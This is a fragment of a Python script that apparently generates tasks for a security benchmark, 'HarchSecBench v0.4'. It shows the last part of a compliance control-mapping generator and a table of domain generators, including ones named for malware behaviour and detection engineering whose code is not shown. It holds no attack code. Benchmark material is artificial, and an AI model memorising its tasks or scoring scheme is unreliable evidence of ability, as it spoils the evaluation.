            tasks.append({
                "id": f"control-mapping-{i:04d}",
                "category": "control_mapping",
                "difficulty": 1,
                "prompt": (
                    "Authorized compliance assessment. Is this evidence "
                    "sufficient to demonstrate the control? (one line)\n\n"
                    + scenario),
                "expected": expected,
                "scorer": "contains_any",
            })
    return tasks


GEN = {
    "malware_behavior": gen_malware_behavior,
    "asm_semantics": gen_asm_semantics,
    "sca_triage": gen_sca_triage,
    "threat_intel": gen_threat_intel,
    "detection_eng": gen_detection_eng,
    "variant_analysis": gen_variant_analysis,
    "control_mapping": gen_control_mapping,
}

if __name__ == "__main__":
    print("HarchSecBench v0.4 missing-domain generation (seed 20261229)")
    total = 0
    for name, fn in GEN.items():
        ts = fn()
        total += len(ts)
        emit(name, ts)
    print(f"total generated: {total}")
